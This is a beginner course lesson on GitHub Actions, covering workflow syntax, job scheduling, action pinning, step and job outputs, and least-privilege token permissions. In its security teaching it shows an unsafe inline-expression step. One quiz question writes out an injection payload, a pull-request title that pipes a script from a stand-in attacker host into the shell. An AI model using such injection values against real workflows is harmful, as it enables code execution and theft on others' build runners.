---
id: C11-L02
course: C11
module: C11-M1
title: GitHub Actions fundamentals
level: beginner
type: hands-on
estimated_minutes: 120
prerequisites: [C11-L01, C09-L09]
environment: saas-free
cost: "Free on a public GitHub repository (standard hosted-runner minutes are free for public repositories). A private repository draws on the GitHub Free plan's monthly allowance; limits checked 2026-11-17, re-check before relying on them."
tools: ["A free GitHub account (manual part)", "Git", "Python 3 with PyYAML (local checks)", "actionlint (optional)"]
diagrams: [C11-D02]
labs: [C11-LAB02]
deprecations: [DEP-38, DEP-51]
status: draft
last_reviewed: 2026-11-17
validated_on: null
---

# GitHub Actions fundamentals

## 1. Lesson introduction

Aisha has the Brewbase repository on GitHub and a pull-request routine that says "run the tests before you ask for a review". Half of the team does, half forgets, and last week a pull request was merged with a lint error that broke the next build. She wants GitHub to run the checks itself on every push and every pull request, and to show a red cross on the pull request when they fail.

GitHub Actions is the feature that does this. Behind a friendly YAML file there is a small machine: GitHub listens for events in your repository, matches them against workflow files, schedules jobs onto runner machines, and streams the results back. You need to understand that machine, not only memorise the syntax, because most beginner problems ("my workflow did not start", "the file is not there in the second job", "403 Resource not accessible by integration") are explained by it.

This lesson teaches the workflow file format, how a run is scheduled and executed, how to use other people's actions safely, how to pass data between steps and jobs, and how to give the automatic token only the permissions it needs. The lab builds a first two-job workflow and passes a computed version from one job to the next.

**The problem this lesson solves:** getting a repository to run checks automatically and trustworthily, with a clear mental model of events, jobs, steps, runners, outputs and permissions.

## 2. Prerequisites

- [C11-L01 Anatomy of a delivery pipeline](L01_Anatomy_Of_A_Delivery_Pipeline.md): triggers, jobs, steps, runners, workspaces, artifacts.
- C09-L09 (pull requests and code review): what a pull request is and what a status check on one means.
- [C06-L14 YAML and JSON syntax primer](../../06_Bash/lessons/L14_YAML_And_JSON_Syntax_Primer.md): mappings, lists, block scalars (`|`) and quoting. A workflow is a YAML file, and YAML mistakes are the most common reason one does not run.
- A free GitHub account and the ability to push to a repository you own.

**Self-check:**

1. What does `run: |` followed by indented lines mean in YAML? (A literal block scalar: the lines are one multi-line string that keeps its line breaks.)
2. What is the difference between a branch and a tag? (A branch moves as you commit; a tag points to one commit and is normally never moved.)
3. Why can two jobs in one pipeline not see each other's files by default? (Each runs on its own runner with its own workspace.)

## 3. Learning objectives

By the end of this lesson you will be able to:

1. Write workflows with events, jobs, steps, runners and expressions, and explain how GitHub schedules them.
2. Use marketplace actions at a pinned version and explain the action runtime and versioning model.
3. Pass data between steps and jobs with outputs and the `GITHUB_OUTPUT` file.
4. Set least-privilege permissions for `GITHUB_TOKEN` at workflow and job level.

## 4. Conceptual explanation

### 4.1 A workflow is a YAML file in `.github/workflows/`

A **workflow** is one YAML file under `.github/workflows/` in the repository. GitHub reads every `*.yml` and `*.yaml` file in that folder, at the commit that triggered the event. A repository can have many workflows. Here is the smallest useful one:

```yaml
name: ci
on: [push, pull_request]
jobs:
  check:
    runs-on: ubuntu-24.04
    steps:
      - uses: actions/checkout@v7
      - run: echo "hello from $GITHUB_REPOSITORY"
```

Four top-level keys carry most of the meaning: `name` (shown in the interface), `on` (the events), `permissions` (what the automatic token may do) and `jobs` (the work). Optional ones include `env` (variables for the whole workflow), `defaults` and `concurrency`.

One YAML oddity: in YAML 1.1 the bare word `on` is a boolean, which is why a Python script that loads a workflow sees `True` as the key. GitHub reads `on:` correctly, so write it as everyone does; just remember it when you write your own tooling (the lab's check script handles it).

### 4.2 Events and filters

An **event** is something that happens in the repository. The four you need first:

| Event | When it fires | Notes |
|---|---|---|
| `push` | Commits are pushed to a branch or tag | Filter with `branches`, `tags`, `paths` |
| `pull_request` | A pull request is opened, updated (new commits) or reopened | By default the workflow runs against the *merge result* of the pull request and its target branch |
| `workflow_dispatch` | Someone starts it manually (button, CLI or API) | Can declare typed `inputs` |
| `schedule` | A cron expression | Times are UTC; scheduled workflows run from the default branch only; runs can be delayed under load |

Filters narrow when an event starts the workflow:

```yaml
on:
  push:
    branches: [main]
    paths: ["orders-api/**"]
  pull_request:
    branches: [main]
  schedule:
    - cron: "17 3 * * 1-5"   # 03:17 UTC, Monday to Friday
  workflow_dispatch:
    inputs:
      target:
        description: "Environment to deploy to"
        type: choice
        options: [dev, staging]
        default: dev
```

Three rules cause most surprises. A workflow whose filters do not match produces **no run at all**, not a skipped run, so "nothing happened" usually means a filter. `branches` and `paths` are combined with AND. And for a `pull_request` from a **fork**, GitHub gives the run a read-only token and no secrets, so a workflow that needs a secret will fail on fork pull requests; that is a security feature (C11-L25).

### 4.3 Jobs, `needs` and runners

`jobs` is a mapping from a job id to its definition. Each job has `runs-on` (which runner image) and `steps`. Jobs with no `needs` start **in parallel**; `needs: other-job` makes a job wait, and it is skipped if the needed job fails (unless you say otherwise with `if`).

```yaml
jobs:
  lint:
    runs-on: ubuntu-24.04
    steps: [...]
  test:
    runs-on: ubuntu-24.04
    steps: [...]
  package:
    needs: [lint, test]
    runs-on: ubuntu-24.04
    steps: [...]
```

`runs-on: ubuntu-24.04` selects a GitHub-hosted Linux image. The convenience label `ubuntu-latest` also exists and currently points to Ubuntu 24.04 (checked 2026-11-17), but "latest" moves on a schedule you do not control; name the version so a runner image change does not alter your builds on a day you did not choose. Images that are gone stop working: `ubuntu-20.04` was removed in April 2025 (DEP-51).

Each job gets a fresh runner. Within a job, steps share the workspace and can read each other's files. The default shell for `run` steps on Linux is `bash -e {0}` (stop at the first failing command); setting `shell: bash` explicitly gives `bash --noprofile --norc -eo pipefail {0}`, which also fails when any stage of a pipe fails. Prefer the second form for scripts with pipes:

```yaml
defaults:
  run:
    shell: bash
```

### 4.4 Contexts, expressions and conditions

Inside `${{ ... }}` you write **expressions** that read **contexts**: `github` (event, ref, sha, actor), `env`, `vars` (repository or organisation variables), `secrets`, `runner`, `job`, `steps`, `needs`, `matrix` and `inputs`.

```yaml
- name: Only on main
  if: github.ref == 'refs/heads/main'
  run: echo "building ${{ github.sha }}"
```

An `if:` does not need the `${{ }}` wrapper. **Status check functions** control behaviour after failures: `success()` (the default for steps), `failure()`, `always()` and `cancelled()`. A cleanup step that must run even when the tests fail uses `if: always()`; a step that uploads a crash report uses `if: failure()`.

A crucial point: `${{ ... }}` is replaced with its value **before the shell runs**. If the value comes from untrusted input (a pull-request title, a branch name), putting it directly inside `run:` lets an attacker inject shell commands. Pass it through an environment variable instead:

```yaml
# Unsafe: the title becomes part of the script text
- run: echo "${{ github.event.pull_request.title }}"
# Safer: the shell reads it as data
- env:
    TITLE: ${{ github.event.pull_request.title }}
  run: echo "$TITLE"
```

The lab applies the safer pattern even for harmless values, to make it a habit.

### 4.5 Actions: reusable steps, and how to trust them

An **action** is a reusable unit you call with `uses:`. There are three kinds:

| Kind | How it is built | Where it runs |
|---|---|---|
| JavaScript action | Node.js code, `runs.using: node24` in its `action.yml` | Directly on the runner, using the runner's bundled Node.js runtime |
| Composite action | A list of steps in `action.yml` (`runs.using: composite`) | On the runner, like inline steps |
| Container action | A Docker image (`runs.using: docker`) | In a container, Linux runners only |

`uses: owner/repo@ref` fetches the action at `ref`, which can be a tag, a branch or a **full commit SHA**:

```yaml
- uses: actions/checkout@v7                                          # moving major tag
- uses: actions/checkout@v7.0.1                                      # exact release tag
- uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1    # v7.0.1 as a commit SHA
```

The differences matter for security. A tag can be moved by whoever controls the repository, so `@v7` means "whatever its maintainers last tagged". A full-length commit SHA cannot be silently changed, which is why GitHub's own hardening guidance recommends pinning third-party actions to a SHA (and keeping a comment with the version for humans). Actions published by GitHub itself under `actions/` are commonly used with major tags; for a random action from the marketplace, pin the SHA and let a dependency bot (C11-L25) propose updates. Never use `@main` or `@master`.

**The runtime changed, and old versions break.** Every JavaScript action declares which Node.js runtime it needs, and the runner provides it. GitHub moved the default for JavaScript actions to Node.js 24 on 16 June 2026 and then removed Node.js 20 from hosted runners (DEP-38; checked 2026-11-17). The current majors of the core actions all declare `node24`: at the time of writing `actions/checkout` v7, `actions/setup-node` v7, `actions/upload-artifact` v7, `actions/download-artifact` v8, `actions/cache` v6. The Docker actions `docker/setup-buildx-action`, `docker/build-push-action` and `docker/login-action` also declare `node24` in their current majors. Two consequences: if you copy a workflow from an old article that uses `actions/checkout@v3`, upgrade it; and if you run **self-hosted runners**, keep the runner software up to date, because new action majors require a recent runner version.

A related removal: `actions/upload-artifact` and `download-artifact` v3 stopped working on 30 January 2025, and `actions/cache` v1 and v2 on 1 March 2025 (DEP-51). If a workflow suddenly fails with a "deprecated version" error, this is the cause; move to a current major.

### 4.6 Passing data: outputs, environment files and state

Steps and jobs communicate through small text files whose paths the runner provides in environment variables. Writing to them is a plain shell append:

| File | Purpose |
|---|---|
| `$GITHUB_OUTPUT` | Step **outputs**: `echo "name=value" >> "$GITHUB_OUTPUT"` |
| `$GITHUB_ENV` | Environment variables for the **following steps** of the same job |
| `$GITHUB_PATH` | Directories added to `PATH` for following steps |
| `$GITHUB_STEP_SUMMARY` | Markdown shown on the run's summary page |
| `$GITHUB_STATE` | Values an **action** saves between its main and post steps (used by action authors) |

The older `::set-output name=x::value` and `::save-state` workflow commands are **deprecated** and print warnings; use the files above (DEP-38).

A step output is read in the same job with `${{ steps.<id>.outputs.<name> }}`. To hand a value to **another job**, declare it as a job output and read it with `needs`:

```yaml
jobs:
  version:
    runs-on: ubuntu-24.04
    outputs:
      build_version: ${{ steps.compute.outputs.build_version }}
    steps:
      - id: compute
        run: echo "build_version=0.1.0+${GITHUB_SHA::7}" >> "$GITHUB_OUTPUT"
  report:
    needs: version
    runs-on: ubuntu-24.04
    steps:
      - env:
          BUILD_VERSION: ${{ needs.version.outputs.build_version }}
        run: echo "version is $BUILD_VERSION"
```

Multi-line values need a delimiter, because the file is read line by line: write `name<<EOF`, the lines, then `EOF`. Outputs are for small strings (versions, SHAs, flags). For files, use artifacts (C11-L03). Never put secrets in outputs; GitHub refuses to pass values it recognises as secrets between jobs.

### 4.7 `GITHUB_TOKEN` and the `permissions` key

Every run receives a temporary token, `GITHUB_TOKEN`, scoped to the repository and valid only while the job runs. Actions use it to check out code, comment on pull requests, push packages and so on. What it may do is controlled by **permissions**. The default for a repository is set in its settings (read-only for new repositories and organisations), but you should not rely on defaults: declare what you need.

```yaml
permissions:
  contents: read          # check out the code; nothing else
jobs:
  publish:
    permissions:
      contents: read
      packages: write     # only this job may push packages
    runs-on: ubuntu-24.04
```

Two rules: when you write a `permissions` block, every scope you do not list becomes `none`; and a job-level block replaces the workflow-level block for that job. Common scopes: `contents`, `pull-requests`, `issues`, `checks`, `packages`, `actions`, `id-token` (for OIDC, C11-L19) and `statuses`. The principle is least privilege: a build job needs `contents: read`; only the job that publishes needs `packages: write`. If a step tries to do more than allowed you will see `Resource not accessible by integration` (HTTP 403).

### 4.8 Logs, re-runs and debugging

Open a run, then a job, to see each step's log. Workflow commands in the output add structure: `echo "::group::Install"` and `echo "::endgroup::"` fold lines; `echo "::error file=app.js,line=3::message"` creates an annotation on the pull request. To get more detail, set the repository secret or variable `ACTIONS_STEP_DEBUG` to `true` (verbose step logs) and `ACTIONS_RUNNER_DEBUG` to `true` (runner diagnostics), or choose **Re-run jobs, Enable debug logging**. Re-run **failed jobs only** to save minutes when one flaky job failed. A re-run uses the *same commit and the same workflow file* as the original run, so editing the workflow does not affect it; push a new commit for that.

### 4.9 Free usage, and running workflows locally

Limits change, so record the date you checked (2026-11-17, from GitHub's billing documentation for Actions):

- **Public repositories:** standard GitHub-hosted runners are free and do not reduce any allowance. This is why this course uses public repositories for hosted labs.
- **Private repositories on the GitHub Free plan:** an included allowance of **USD 12 of usage per month**, which at the standard Linux 2-core rate of USD 0.006 per minute works out to about **2,000 minutes** (my calculation from the published rate, not a figure GitHub states), plus 500 MB of artifact and package storage and 10 GB of cache per repository.
- **Self-hosted runners** are listed as free of charge and do not reduce the allowance. In this course they are used **only on private repositories** (Coordinator decision Q4): anyone who can open a pull request against a public repository could otherwise run code on your machine.

For quick iteration without pushing commits, **act** (an open-source tool) runs workflows in local Docker containers. It is useful for syntax and logic, but it is not GitHub: its images differ from the hosted runners, some contexts and services are missing or approximate, and secrets and the token need manual setup. Treat a green `act` run as a hint and the hosted run as the truth. Validate syntax with `actionlint` before pushing (section 7.4).

## 5. Architecture and working principles

### 5.1 How a run is scheduled and executed

```mermaid
%% C11-D02 How a GitHub Actions run is scheduled and executed
%% Used in: C11-L02. Alt text: A sequence diagram with a developer, the repository, the Actions service and a runner. A push event reaches the Actions service, which reads the workflow files at that commit, creates a run and queues each job. A runner connects outward to the service, receives a job, downloads the actions it needs, executes the steps while streaming logs, and reports the result. The service then posts the status back to the commit or pull request.
sequenceDiagram
    autonumber
    actor Dev as Developer
    participant Repo as Repository
    participant Svc as Actions service
    participant Run as Runner
    Dev->>Repo: git push / open pull request
    Repo->>Svc: event (push, pull_request, ...)
    Svc->>Repo: read .github/workflows/*.yml at that commit
    Svc->>Svc: match events and filters, create a run
    Svc->>Svc: queue jobs whose needs are satisfied
    Run->>Svc: poll for work (outbound HTTPS)
    Svc-->>Run: job definition, steps and a short-lived GITHUB_TOKEN
    Run->>Repo: download actions and check out code
    loop each step
        Run->>Run: execute step in the workspace
        Run-->>Svc: stream log lines and outputs
    end
    Run-->>Svc: job result (success, failure, cancelled)
    Svc->>Svc: start dependent jobs (needs)
    Svc-->>Repo: post check status on the commit or pull request
    Repo-->>Dev: green check or red cross
```

*Figure C11-D02. How a GitHub Actions run is scheduled and executed.*

How to read it:

1. A push or a pull request in the repository produces an **event**, which GitHub sends to the Actions service (steps 1 and 2).
2. The service **reads the workflow files at the triggering commit**, compares the event and its filters with every workflow, and creates a **run** for each match (steps 3 and 4). A workflow with no matching filter creates nothing.
3. Jobs whose `needs` are satisfied are **queued** (step 5). Jobs without `needs` are all queued at once.
4. A **runner** that matches `runs-on` polls the service **outbound over HTTPS** (step 6). This is why a runner behind a firewall needs no inbound port, and also why a self-hosted runner executes whatever job the service hands it.
5. The service hands over the job: the steps, the contexts and a short-lived `GITHUB_TOKEN` (step 7). The runner downloads the actions and checks out the code (step 8).
6. Each step runs in the workspace; log lines and outputs stream back to the service (the loop, steps 9 and 10).
7. The job finishes with a result; the service starts jobs that were waiting for it (steps 11 and 12) and finally posts the **status** that you see as a green check or a red cross on the commit or pull request (steps 13 and 14).

Alt text: a developer pushes; the repository notifies the Actions service; the service reads the workflow, queues jobs, a runner polls and executes steps while streaming logs, reports a result, dependent jobs start, and the status returns to the pull request.

### 5.2 Why "nothing happened" and "the file is missing" are the two classic problems

The model explains them directly:

- **No run appears.** The service never created one, so look at the *selection* step: a `branches` or `paths` filter that does not match; the workflow file is not on the branch that the event refers to (for `schedule` it must be on the default branch); the file has a YAML syntax error (the Actions tab then shows an error banner for the workflow file); or the event is a fork pull request waiting for approval.
- **A file from job A is missing in job B.** The loop in the diagram runs on *one* runner for *one* job. Job B is another runner with a fresh workspace. Use an artifact or an output.
- **A job waits "Queued" for a long time.** Step 6 never happened: no runner matches `runs-on` (a typo such as `ubuntu-24.4`, or a self-hosted label nobody has), or all runners are busy.

### 5.3 Anatomy of a job log

A run's log is the most useful teaching tool: a hosted job starts with **Set up job**, which prints the runner image name and version, the permissions the token received and the actions it downloaded, then your steps in order, then post-job steps (an action's cleanup, such as saving a cache) and **Complete job**. When you diagnose a problem, read **Set up job** first: it tells you which image you ran on and which `GITHUB_TOKEN` permissions were in effect, and that settles many questions before you read a single step.

## 6. Real-world engineering examples

**Example 1: the workflow that never ran.** A team adds `paths: ["src/**"]` to a pull-request workflow, but their code lives in `services/orders-api/src`. No pull request ever triggers a run; because there is no run there is no red cross, and the check never appears at all. Weeks later someone notices that "CI is green" meant "CI is not running". The fix: correct the path filter, and make the check **required** (C11-L03) so a missing check blocks the merge instead of passing silently.

**Example 2: the over-powered token.** A workflow copied from a blog post has no `permissions` block, and the repository default is read-write. A compromised third-party action inherits a token that can push to the repository. After adding `permissions: contents: read` at the top and `packages: write` only on the publishing job, the same compromise could no longer write code. (Illustrative scenario.)

**Example 3: pinning after a surprise.** A project uses `some-org/setup-tool@v2`. The maintainer moves the `v2` tag to a release with a changed default, and the next build changes behaviour with no commit in the project. The team pins the action to a full SHA with a comment `# v2.3.1`, and lets an update bot open reviewed pull requests for new versions.

These are composites of common patterns, not accounts of specific organisations.

## 7. Technical demonstration

> Environment: a public GitHub repository (so hosted minutes are free) and, for the local checks, a Linux shell with Python 3, PyYAML and optionally actionlint. Hosted-run output below is shown as a guide to what to expect; the exact wording and timings on your run will differ.

### 7.1 The two-job workflow

This is the workflow of C11-LAB02, saved as `.github/workflows/hello.yml`:

```yaml
name: hello-brewbase

on:
  push:
    branches: [main]
  pull_request:
  workflow_dispatch:

permissions:
  contents: read

jobs:
  version:
    runs-on: ubuntu-24.04
    outputs:
      build_version: ${{ steps.compute.outputs.build_version }}
    steps:
      - uses: actions/checkout@v7
      - name: Environment information
        run: |
          echo "event:   $GITHUB_EVENT_NAME"
          echo "sha:     $GITHUB_SHA"
          echo "runner:  $RUNNER_OS / $RUNNER_ARCH"
      - name: Compute the build version
        id: compute
        run: |
          base="0.1.0"
          short_sha="${GITHUB_SHA::7}"
          echo "build_version=${base}+${short_sha}" >> "$GITHUB_OUTPUT"

  report:
    needs: version
    runs-on: ubuntu-24.04
    steps:
      - name: Show the version computed by the first job
        env:
          BUILD_VERSION: ${{ needs.version.outputs.build_version }}
        run: echo "The first job computed version $BUILD_VERSION"
```

What each part does:

- `on:` runs it on pushes to `main`, on **every** pull request, and from the **Run workflow** button.
- `permissions: contents: read` gives the token read access to the repository contents and nothing else.
- `version` has an `outputs` entry that republishes the step output of `compute`; `report` has `needs: version` and reads it through `needs.version.outputs.build_version`, passed to the shell through an environment variable.
- The step that computes the version appends one line to the file named by `GITHUB_OUTPUT`. `${GITHUB_SHA::7}` is shell substring syntax: the first seven characters of the commit SHA.

Check the script logic on your own machine before you push, by running it with a fake output file:

```bash
export GITHUB_SHA=0123456789abcdef0123456789abcdef01234567
export GITHUB_OUTPUT=$(mktemp)
base="0.1.0"; short_sha="${GITHUB_SHA::7}"
echo "build_version=${base}+${short_sha}" >> "$GITHUB_OUTPUT"
cat "$GITHUB_OUTPUT"
```

```text
build_version=0.1.0+0123456
```

### 7.2 What the run looks like

After you push, the **Actions** tab lists the run. The run page shows a graph with `version` on the left and `report` on the right, joined by an arrow because of `needs`. The log of `report` ends with:

```text
The first job computed version 0.1.0+3f9c2ab
```

(`3f9c2ab` stands for the first seven characters of your commit SHA.) Open a pull request from a branch: the same workflow runs again, and a check named after the workflow and job appears at the bottom of the pull request.

### 7.3 The permission error, on purpose

Add a step to `report` that tries to write to the repository with the read-only token:

```yaml
      - name: Try to create an issue
        env:
          GH_TOKEN: ${{ github.token }}
        run: gh issue create --title "test" --body "from CI" --repo "$GITHUB_REPOSITORY"
```

The run fails with an error of this form:

```text
GraphQL: Resource not accessible by integration (createIssue)
```

That is the least-privilege setting doing its job. The fix, if the workflow really should create issues, is to grant `issues: write` **on that job only**. Remove the step again.

### 7.4 Lint before you push

`actionlint` is a static checker for workflow files. It parses the YAML, checks the structure and the expressions, runs ShellCheck on `run:` scripts if ShellCheck is installed, and flags unknown contexts.

```bash
bash <(curl -s https://raw.githubusercontent.com/rhysd/actionlint/main/scripts/download-actionlint.bash)
./actionlint .github/workflows/hello.yml
```

Silence means no problems. A mistake produces lines such as `hello.yml:14:9: ... [expression]`. Try breaking the file (write `${{ needs.versoin.outputs.build_version }}`) and read the message.

### 7.5 Debug logging

On a run page choose **Re-run jobs**, then **Enable debug logging**. The log gains `##[debug]` lines with more detail about each step and how expressions were evaluated. Turn it off again afterwards: debug logs are verbose and can show more than you want to keep.

## 8. Hands-on lab

**C11-LAB02: A first workflow on Brewbase.** Tier `saas-free`, free on a public repository. About 60 minutes. Partly automated: the scripted part validates the workflow file locally; the hosted part (push, run graph, pull request) is manual because it needs your GitHub account.

1. `bash setup.sh` creates `~/c11-lab02/brewbase-actions`, a Git repository with an empty `.github/workflows/` folder.
2. Write `.github/workflows/hello.yml` as in 7.1 (or run `bash solution.sh` to install the reference and compare).
3. Run `bash check.sh`: it checks the structure, runs the compute step locally and runs actionlint if present.
4. On GitHub create a **public** repository, push, and open the **Actions** tab. Confirm the run graph shows both jobs and that `report` prints the first job's output.
5. Create a branch, change the README, open a pull request, and confirm the workflow runs for it.
6. Break something on purpose (a wrong `needs` name, a wrong path filter) and see how it fails.

The lab folder's `README.md` has expected output and troubleshooting.

## 9. Common mistakes and troubleshooting

| Symptom | Likely cause | Fix |
|---|---|---|
| No run appears after a push | A `branches` or `paths` filter does not match; the file is not on that branch; YAML error | Check the filters against the changed files; look for an error banner on the workflow in the Actions tab; run actionlint |
| Workflow does not appear in the Actions tab | File is not under `.github/workflows/` or does not end in `.yml`/`.yaml` | Fix the path and extension |
| Job stays "Queued" | No runner matches `runs-on` | Fix the label (`ubuntu-24.04`), or start a self-hosted runner |
| `Resource not accessible by integration` | Token lacks a permission | Add the single needed scope to that job's `permissions` |
| Second job cannot find a file | Separate runner and workspace | Upload and download an artifact, or merge the steps into one job |
| `Unexpected value 'runs-on'` or similar structure error | Indentation or wrong key level | Run actionlint; compare with the example |
| Output is empty in the second job | Missing job-level `outputs`, wrong step `id`, or the value was written with `set-output` | Declare `outputs:` on the job; use `>> "$GITHUB_OUTPUT"` |
| `Warning: The set-output command is deprecated` | Old syntax | Write to `$GITHUB_OUTPUT` |
| Workflow fails with "This request has been automatically failed because it uses a deprecated version of actions/upload-artifact: v3" | Old artifact action | Upgrade to the current major |
| Action fails with a Node.js runtime error | Action built for a removed Node.js runtime | Upgrade to a version that declares `node24` |

## 10. Best practices

- **Name the runner image** (`ubuntu-24.04`) and the action versions; pin third-party actions to a full commit SHA.
- **Declare `permissions` on every workflow**, starting from `contents: read`, and widen per job.
- **Pass untrusted values through `env:`**, not inline in `run:` scripts.
- **Use `$GITHUB_OUTPUT`**, never `set-output`.
- **Keep workflow files small and readable;** move long scripts into files in the repository so they can be tested locally.
- **Lint with actionlint** before you push, and make a check *required* so that a silently missing workflow cannot pass.
- **Set `concurrency`** on branches where an old run becomes useless once a new commit arrives, to save minutes.
- **Re-check free limits** before you rely on them; they change.

## 11. Knowledge check

Answers are in `exercises/L02_answers.md`.

1. **(Multiple choice)** A workflow has `on: { push: { branches: [main], paths: ["orders-api/**"] } }`. You push a commit to `main` that changes only `README.md`. What happens?
   a) the workflow runs and all jobs are skipped  b) the workflow does not run at all  c) the workflow runs because the branch matches  d) GitHub reports a failed run

2. **(Multiple choice)** Which line correctly makes a value available to later steps of the same job as a step output?
   a) `echo "::set-output name=v::1"`  b) `echo "v=1" >> "$GITHUB_OUTPUT"`  c) `export v=1`  d) `echo "v=1" >> "$GITHUB_ENV"` and read `steps.x.outputs.v`

3. **(Predict the output)** Job `a` has `outputs: { v: ${{ steps.s.outputs.v }} }` and a step `id: s` that writes `v=7`. Job `b` has no `needs`. It runs `echo "${{ needs.a.outputs.v }}"`. What does `b` print, and what is the one-line change that makes it print 7 and run after `a`?

4. **(Conceptual)** Why is `uses: some/action@v3` weaker than `uses: some/action@<40-character SHA>` from a security point of view, and what does the SHA cost you in convenience? How do teams reduce that cost?

5. **(Scenario)** A workflow has `permissions: { contents: read }` at the top. One job needs to comment on pull requests. Another job only builds. Write the `permissions` configuration so that only the commenting job can write pull-request data, and say what happens to the build job's other permissions.

6. **(Scenario)** A pull request's title is `"; curl http://evil.example/x | sh; "` and a step contains `run: echo "Title: ${{ github.event.pull_request.title }}"`. Explain what goes wrong and rewrite the step so the title is treated as data.

7. **(Practical)** Your cron schedule `0 2 * * *` is in the workflow on a feature branch only, and nothing runs at 02:00. Give two reasons, using what you know about how schedules work.

8. **(Conceptual)** Two jobs both run `ubuntu-24.04`. Job 1 creates `build/out.txt`. Job 2 reads it and fails. Draw (in words) what exists on each runner and give two ways to fix it.

9. **(Scenario)** A private repository's workflows stop with a billing message in the middle of the month. List what you would check and two ways to continue without paying (consider what you learned about public repositories and runners).

## 12. Practical assignment

**Scenario.** Brewbase wants a small, safe workflow skeleton that all component repositories will copy. It must be correct on pull requests, tell the team what it ran, and be minimal in privileges.

**Requirements.** Complete **C11-LAB02** and then extend `hello.yml` (or add `skeleton.yml`) so that:

1. It runs on `push` to `main`, on every `pull_request`, and by hand with a choice input `reason` (`routine` or `hotfix`).
2. It sets `permissions: contents: read` at workflow level, `concurrency` so that a newer push to the same branch cancels an older run, and `defaults.run.shell: bash`.
3. Job `lint-workflows` runs `actionlint` (download the pinned release script or use a container) and fails on any finding.
4. Job `version` outputs `build_version` in the form `0.1.0+<7-char SHA>` and also writes a Markdown line to `$GITHUB_STEP_SUMMARY` containing the version and the event name.
5. Job `report` needs both jobs and prints the version. Any value from the event that you print goes through `env:`.
6. In `RUNS.md` record: the URL of one successful run and one run you broke on purpose (for example, by an invalid `needs` name that actionlint catches), and one sentence explaining what each log's **Set up job** section told you.

Acceptance: `bash check.sh` prints PASS for the structure checks; the successful run shows three jobs (the graph shows `report` after the other two); the broken run fails in `lint-workflows` before `report`; the summary page shows the version line; the workflow runs once, not twice, when you push two commits quickly to the same branch (the first is cancelled). Hints: `exercises/L02_hints.md`. Reference solution: `exercises/L02_solution.md`.

## 13. Lesson summary

- A workflow is a YAML file in `.github/workflows/`, read at the triggering commit. Events plus filters decide whether a run exists at all.
- Jobs run in parallel unless `needs` orders them; each job has its own runner and workspace. Steps share the workspace of their job.
- Expressions (`${{ }}`) are evaluated before the shell runs; pass untrusted data through `env:`.
- Actions come in JavaScript, composite and container forms. Pin versions; pin third-party actions to a full SHA. Current core action majors declare `node24`; Node.js 20 is gone from hosted runners and old artifact and cache majors no longer work.
- Pass data with `$GITHUB_OUTPUT` (steps), job `outputs` plus `needs` (jobs), and artifacts (files). `set-output` is deprecated.
- `GITHUB_TOKEN` permissions default to what the repository allows; declare `permissions` explicitly and give write scopes only to the jobs that need them.
- Debug with the run log, **Set up job**, debug logging and actionlint. Public repositories are free on hosted runners; private ones use a monthly allowance (about 2,000 Linux minutes on the Free plan, checked 2026-11-17).

**Next:** C11-L03 builds complete CI for the Node.js `orders-api` on this foundation: caching, tests, coverage gates, service containers and required checks.

## 14. Further learning

All optional.

- **GitHub Actions documentation** (GitHub): the reference for workflow syntax, contexts, events and billing. https://docs.github.com/en/actions
- **GitHub Actions: Secure use reference** (GitHub): pinning, permissions, script injection and runner hardening, which C11-L25 builds on. https://docs.github.com/en/actions/reference/security/secure-use
- **Continuous Integration** (Martin Fowler): why the checks you just automated matter. https://martinfowler.com/articles/continuousIntegration.html
